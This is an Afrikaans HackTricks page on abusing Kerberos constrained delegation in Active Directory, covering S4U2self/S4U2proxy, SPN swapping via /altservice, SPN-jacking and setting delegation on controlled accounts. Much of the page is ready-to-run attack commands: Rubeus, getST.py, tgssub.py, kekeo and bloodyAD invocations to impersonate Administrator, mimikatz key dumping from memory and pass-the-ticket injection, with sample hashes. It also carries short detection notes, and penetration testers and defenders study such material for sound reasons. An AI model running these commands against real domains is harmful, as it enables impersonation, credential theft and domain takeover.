# <span class="translation-source-anchor" id="constrained-delegation"></span>Beperkte delegering

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>Beperkte delegering

Deur dit te gebruik, kan ’n domeinadministrateur ’n rekenaar **toelaat** om ’n gebruiker of rekenaar **na te boots** teenoor enige **diens** van ’n masjien.

- **Diens vir gebruiker na self (_S4U2self_):** Enige **diensrekening wat ’n SPN besit** kan gewoonlik ’n TGS vir homself namens ’n willekeurige gebruiker verkry. As die rekening ook [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) in _userAccountControl_ het, is daardie TGS **aanstuurbaar**, wat protokoloorgang direk nuttig maak vir **klassieke beperkte delegering**.
- **Diens vir gebruiker na instaanbediener (_S4U2proxy_):** ’n **diensrekening** kan ’n TGS namens ’n gebruiker verkry vir die SPN’s wat in **msDS-AllowedToDelegateTo** gelys is. Die bewyskaartjie wat in S4U2Proxy gebruik word, moet ’n **aanstuurbare** kaartjie na die delegerende diens wees: óf ’n werklike kliënt-na-diens-kaartjie wat van die slagoffer afgevang is, óf een wat met **S4U2Self + T2A4D** gegenereer is.

**Let wel**: As ’n gebruiker in AD as ‘_Rekening is sensitief en kan nie gedelegeer word nie_’ gemerk is, of ’n lid van **Protected Users** is, sal jy hulle gewoonlik **nie kan naboots nie** deur beperkte delegering. In moderne domeine, verkies **AES** -materiaal bo aannames wat slegs RC4 gebruik wanneer rekeninge geteiken word waarvoor delegering geaktiveer is.

Dit beteken dat as jy die **hash van die diens kompromitteer** , jy **gebruikers kan naboots** en namens hulle **toegang** tot enige **diens** op die aangeduide masjiene kan verkry (moontlike **voorregteverhoging**).

Boonop sal jy **nie net toegang hê tot die diens wat die gebruiker kan naboots nie, maar ook tot enige diens** , omdat die SPN (die aangevraagde diensnaam) nie nagegaan word nie (in die kaartjie is hierdie deel nie geënkripteer of onderteken nie). Daarom kan jy, as jy toegang tot die **CIFS-diens** het, ook toegang tot die **HOST-diens** verkry deur byvoorbeeld die `/altservice`-vlag in Rubeus te gebruik. Dieselfde swakheid met die omruiling van SPN’s word uitgebuit deur **Impacket getST -altservice** en ander gereedskap.

Ook is **LDAP-dienstoegang op ’n DC** nodig om ’n **DCSync** uit te buit.

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**Operateursnota:** moenie slegs **ADUC** - of BloodHound-skermskote vertrou vir die beoordeling van **gMSA/sMSA** nie. Daardie rekeninge verberg dikwels die gewone Delegering-oortjie; enumereer dus die rou **`userAccountControl`** - en **`msDS-AllowedToDelegateTo`** -kenmerke direk.

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>Protokoloorgang teenoor Kerberos-alleen-beperkte delegering

As die gekompromitteerde rekening **T2A4D** het, kan jy gewoonlik die volledige **`S4U2Self -> S4U2Proxy`** -ketting voltooi met slegs die dienssleutel/TGT.<sup>[[2]](#references)</sup>

As dit slegs **`msDS-AllowedToDelegateTo`** het (die klassieke modus “**Gebruik slegs Kerberos**”), kan die delegering steeds uitgebuit word, maar die bewyskaartjie vir S4U2Proxy moet ’n **aanstuurbare gebruiker-na-diens-kaartjie** vir die delegerende diens wees. Een manier is om ’n slagoffer se TGS uit **LSASS/ccache** af te vang en dit aan die tweede fase te voer (`/tgs:` in Rubeus). ’n **Nie-aanstuurbare** S4U2Self-kaartjie is **nie** genoeg vir klassieke beperkte delegering nie; as dit jou enigste bewyskaartjie is, kyk eerder na [hulpbron-gebaseerde beperkte delegering](resource-based-constrained-delegation.md).<sup>[[2]](#references)</sup>

Nog ’n voorwaardelike roete is ’n eerste [RBCD](resource-based-constrained-delegation.md)-sprong na die delegerende diens: as dit ’n **aanstuurbare** kaartjie vir die beoogde gebruiker en diens oplewer, kan daardie kaartjie as bewys vir ’n latere Kerberos-alleen-S4U2Proxy-sprong getoets word. Bevestig die eerste kaartjie se vlae, die delegerende diens se SPN, sy teiken-toelatingslys en enige beperkings op gebruikerdelegering; beheer oor ’n RBCD-kenmerk alleen bewys nie dat die tweede sprong moontlik is nie.

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>Notas oor beperkte delegering oor domeingrense heen (2025+)

Sedert **Windows Server 2012/2012 R2** ondersteun die KDC **beperkte delegering oor domeine/woude heen** via S4U2Proxy-uitbreidings. Moderne weergawes (Windows Server 2016–2025) behou hierdie gedrag en voeg twee PAC-SID's by om protokolomskakeling aan te dui:<sup>[[1]](#references)</sup>

- `S-1-18-1` (**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**) wanneer die gebruiker normaalweg geverifieer het.
- `S-1-18-2` (**SERVICE_ASSERTED_IDENTITY**) wanneer 'n diens die identiteit deur protokolomskakeling bevestig het.

Verwag `SERVICE_ASSERTED_IDENTITY` binne die PAC wanneer protokolomskakeling oor domeine heen gebruik word; dit bevestig dat die S4U2Proxy-stap geslaag het.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Impacket-/Linux-gereedskap (altservice en volledige S4U)

Onlangse Impacket (0.11.x+) bied dieselfde S4U-ketting en SPN-omruiling as Rubeus:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

As jy verkies om eers die gebruiker-ST te vervals (bv. met slegs 'n vanlyn hash), kombineer **ticketer.py** met **getST.py** vir S4U2Proxy. `tgssub.py` is ook handig wanneer jy reeds 'n werkende ccache het en net die diensklas vir dieselfde gasheer moet omruil. Sien die oop Impacket-kwessie #1713 vir huidige eienaardighede (KRB_AP_ERR_MODIFIED wanneer die vervalste ST nie met die SPN-sleutel ooreenstem nie).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN-kaping: herleiding van 'n teiken vir beperkte delegering

Klassieke beperkte delegering magtig 'n **SPN-string** in `msDS-AllowedToDelegateTo`, nie 'n onveranderlike teiken-SID nie. Tydens S4U2Proxy bepaal die KDC watter rekening tans daardie SPN besit en enkripteer die dienstekaartjie met daardie rekening se langtermynsleutel. Daarom kan beheer oor die delegerende rekening plus `WriteSPN`-toegang tot 'n ander diens-/rekenaarrekening 'n onveranderde delegeringsbeperking herlei sonder `SeEnableDelegationPrivilege`.<sup>[[5]](#references)[[6]](#references)</sup>

Daar is twee variante:<sup>[[5]](#references)</sup>

- **Spook-SPN-kaping:** die toegelate SPN is weesgelaat omdat die voormalige eienaar daarvan geskrap of hernoem is, of omdat die SPN verwyder is. Voeg dit direk by die verlangde teikenrekening.
- **Lewendige SPN-kaping:** die SPN behoort steeds aan 'n bronrekening. Validering van duplikaat-SPN's blokkeer gewoonlik die skryfaksie na die bestemming, dus is `WriteSPN` op albei objekte nodig: verwyder dit van die bron, voeg dit by die teiken, verkry die kaartjie en herstel die oorspronklike registrasie.

Die volgende geabstraheerde Linux-proses verskuif 'n toegelate SPN, voer S4U uit as die gekompromitteerde delegerende prinsipaal en herskryf die diensnaam van die kaartjie na 'n bruikbare diens op die nuwe teiken.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice` is die tweede, afsonderlike primitief. Die S4U2Proxy-kaartjie is geënkripteer vir die rekening wat nou `$DELEGATED_SPN` besit; omdat die kaartjiediensnaam (`sname`) buite die geënkripteerde kaartjieliggaam is, kan gereedskap 'n ander diensklas/gasheernaam invoeg waarvan die diens dieselfde rekeningse sleutel gebruik. SPN-kaping verander eerstens **watter rekeningsleutel** die kaartjie beskerm, terwyl diensklasvervanging verander **waar die kaartjie aangebied word**.<sup>[[5]](#references)[[6]](#references)</sup>

By lewendige kaping moet die twee LDAP-skryfbewerkings onmiddellik ná die verkryging van die kaartjie omgekeer word om te voorkom dat die wettige diens ontwrig word. Op domeinbeheerders (DC's) waar ouditering van rekenaarrekeninge geaktiveer is, soek na Sekuriteitsgebeurtenis **4742** waar `servicePrincipalName` van een rekenaar verwyder en kort daarna by 'n ander gevoeg word, veral wanneer die SPN-gasheernaam verskil van die bestemming se `dNSHostName`. Korreleer dit met gebeurtenis **4769**: S4U2Self gebruik dieselfde rekening as kliënt/diens, terwyl S4U2Proxy **Transited Services** invul.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>Delegering op 'n beheerde rekening instel

Hierdie metode vereis **effektiewe skryftoegang** tot die delegeringskenmerke van die rekenaar- of diensrekening (byvoorbeeld `GenericAll`, of `WriteDACL` gevolg deur 'n ACL-wysiging) **en** die gebruikerreg `SeEnableDelegationPrivilege` vir die rekening wat die LDAP-wysiging aanbring. Microsoft vereis hierdie voorreg wanneer `msDS-AllowedToDelegateTo` gewysig word; objekbeheervoorregte alleen omseil dit nie. Kontroleer albei voorvereistes voordat jy ’n LDAP-kliënt soos **bloodyAD** gebruik om protokol-oorgang- delegasie in te stel.<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

’n Bestaande rekenaarrekening kan ’n kandidaat wees, selfs wanneer `ms-DS-MachineAccountQuota` nul is; daardie kwota beperk die verstekroete vir die skep van nuwe rekenaars, nie regte oor ’n bestaande objek nie. Om die gekonfigureerde delegasie te gebruik, het jy ook beheer oor die delegasierekening se sleutel of wagwoord nodig, ’n geldige dienshoofnaam en ’n teikengebruiker wie se geloofsbriewe gedelegeerbaar is. Hierdie voorwaardes en effektiewe toegang tot die gids moet afsonderlik nagegaan word.

- Stap 1: **Kry die TGT van die toegelate diens**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> Daar is **ander maniere om ’n TGT-kaartjie te verkry** of die **RC4** of **AES256** sonder om SYSTEM op die rekenaar te wees, soos die Printer Bug en onbeperkte delegasie, NTLM-aflosaanvalle en misbruik van Active Directory Certificate Services
>
> **As jy net daardie TGT-kaartjie (of hash) het, kan jy hierdie aanval uitvoer sonder om die hele rekenaar te kompromitteer.**

- Stap 2: **Kry ’n TGS vir die diens deur jou as die gebruiker voor te doen**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**Meer inligting op ired.team.**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) en [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Oorsig van Kerberos-beperkte delegasie (Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Misbruik van delegasie met Impacket (Deel 2): Beperkte delegasie (Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Kerberos-beperkte delegasie (ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity het die domein vernietig: ’n Aanvallende oorsig van Kerberos (SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir - SPN-jacking: ’n randgeval in WriteSPN-misbruik](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf - HTB Seerower](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
